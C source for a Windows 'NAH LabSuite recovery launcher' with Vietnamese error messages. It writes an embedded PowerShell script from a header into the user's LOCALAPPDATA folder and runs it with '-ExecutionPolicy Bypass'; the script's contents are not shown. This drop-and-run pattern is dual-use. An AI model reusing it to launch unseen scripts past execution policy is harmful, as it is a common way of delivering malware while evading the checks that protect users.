/* NAH LabSuite signed self-contained Windows recovery launcher, no C runtime. */
typedef unsigned short WCHAR;
typedef const WCHAR* LPCWSTR;
typedef WCHAR* LPWSTR;
typedef void* HANDLE;
typedef void* HWND;
typedef unsigned long DWORD;
typedef int BOOL;
typedef int INT;
typedef void* HINSTANCE;
#define GENERIC_WRITE 0x40000000u
#define FILE_SHARE_READ 1u
#define CREATE_ALWAYS 2u
#define FILE_ATTRIBUTE_NORMAL 0x80u
#define INVALID_HANDLE_VALUE ((HANDLE)-1)
#define SW_SHOWNORMAL 1
#define MB_ICONERROR 0x10u
__declspec(dllimport) DWORD __stdcall GetEnvironmentVariableW(LPCWSTR,LPWSTR,DWORD);
__declspec(dllimport) BOOL __stdcall CreateDirectoryW(LPCWSTR,void*);
__declspec(dllimport) HANDLE __stdcall CreateFileW(LPCWSTR,DWORD,DWORD,void*,DWORD,DWORD,HANDLE);
__declspec(dllimport) BOOL __stdcall WriteFile(HANDLE,const void*,DWORD,DWORD*,void*);
__declspec(dllimport) BOOL __stdcall FlushFileBuffers(HANDLE);
__declspec(dllimport) BOOL __stdcall CloseHandle(HANDLE);
__declspec(dllimport) DWORD __stdcall GetSystemDirectoryW(LPWSTR,DWORD);
__declspec(dllimport) LPWSTR __stdcall lstrcpyW(LPWSTR,LPCWSTR);
__declspec(dllimport) LPWSTR __stdcall lstrcatW(LPWSTR,LPCWSTR);
__declspec(dllimport) void __stdcall ExitProcess(DWORD);
__declspec(dllimport) INT __stdcall MessageBoxW(HWND,LPCWSTR,LPCWSTR,unsigned);
__declspec(dllimport) HINSTANCE __stdcall ShellExecuteW(HWND,LPCWSTR,LPCWSTR,LPCWSTR,LPCWSTR,INT);
#include "NAH-Recovery-Payload.h"
static void fail(LPCWSTR msg,DWORD code){MessageBoxW(0,msg,(LPCWSTR)L"NAH LabSuite - Khoi phuc cap nhat",MB_ICONERROR);ExitProcess(code);}
void __stdcall wWinMainCRTStartup(void){
 WCHAR local[2000],dir[2400],script[2600],shell[700],args[3100];
 DWORD n,got=0;HANDLE f;HINSTANCE result;
 n=GetEnvironmentVariableW((LPCWSTR)L"LOCALAPPDATA",local,2000);
 if(!n||n>=1999)fail((LPCWSTR)L"Khong tim thay thu muc nguoi dung.",2);
 lstrcpyW(dir,local);lstrcatW(dir,(LPCWSTR)L"\\NAH-LabSuite-Updates");
 CreateDirectoryW(dir,0);
 lstrcpyW(script,dir);lstrcatW(script,(LPCWSTR)L"\\NAH-Recovery-Runner.ps1");
 f=CreateFileW(script,GENERIC_WRITE,FILE_SHARE_READ,0,CREATE_ALWAYS,FILE_ATTRIBUTE_NORMAL,0);
 if(f==INVALID_HANDLE_VALUE)fail((LPCWSTR)L"Khong ghi duoc trinh khoi phuc.",3);
 if(!WriteFile(f,NAH_RECOVERY_PAYLOAD,(DWORD)NAH_RECOVERY_PAYLOAD_SIZE,&got,0)
  ||got!=(DWORD)NAH_RECOVERY_PAYLOAD_SIZE){CloseHandle(f);fail((LPCWSTR)L"Tep khoi phuc khong day du.",4);}
 FlushFileBuffers(f);CloseHandle(f);
 n=GetSystemDirectoryW(shell,700);
 if(!n||n>=480)fail((LPCWSTR)L"Khong tim thay Windows PowerShell.",5);
 lstrcatW(shell,(LPCWSTR)L"\\WindowsPowerShell\\v1.0\\powershell.exe");
 lstrcpyW(args,(LPCWSTR)L"-NoLogo -NoProfile -ExecutionPolicy Bypass -File \"");
 lstrcatW(args,script);lstrcatW(args,(LPCWSTR)L"\"");
 result=ShellExecuteW(0,(LPCWSTR)L"open",shell,args,dir,SW_SHOWNORMAL);
 if((unsigned long long)result<=32)fail((LPCWSTR)L"Khong khoi chay duoc trinh khoi phuc Windows.",6);
 ExitProcess(0);
}